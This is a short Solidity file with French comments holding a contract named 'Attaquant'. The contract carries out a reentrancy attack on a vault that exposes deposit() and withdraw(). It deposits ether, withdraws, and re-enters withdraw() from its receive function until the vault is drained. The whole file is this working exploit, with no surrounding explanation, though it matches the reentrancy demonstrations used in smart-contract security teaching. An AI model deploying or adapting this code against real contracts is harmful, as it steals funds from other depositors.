// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface ICoffre {
    function deposit() external payable;

    function withdraw() external;
}

/// Rappelle withdraw() jusqu'a vider le coffre.
contract Attaquant {
    ICoffre public cible;

    constructor(address _cible) {
        cible = ICoffre(_cible);
    }

    function attack() external payable {
        cible.deposit{value: msg.value}();
        cible.withdraw();
    }

    receive() external payable {
        if (address(cible).balance >= msg.value) {
            cible.withdraw();
        }
    }
}
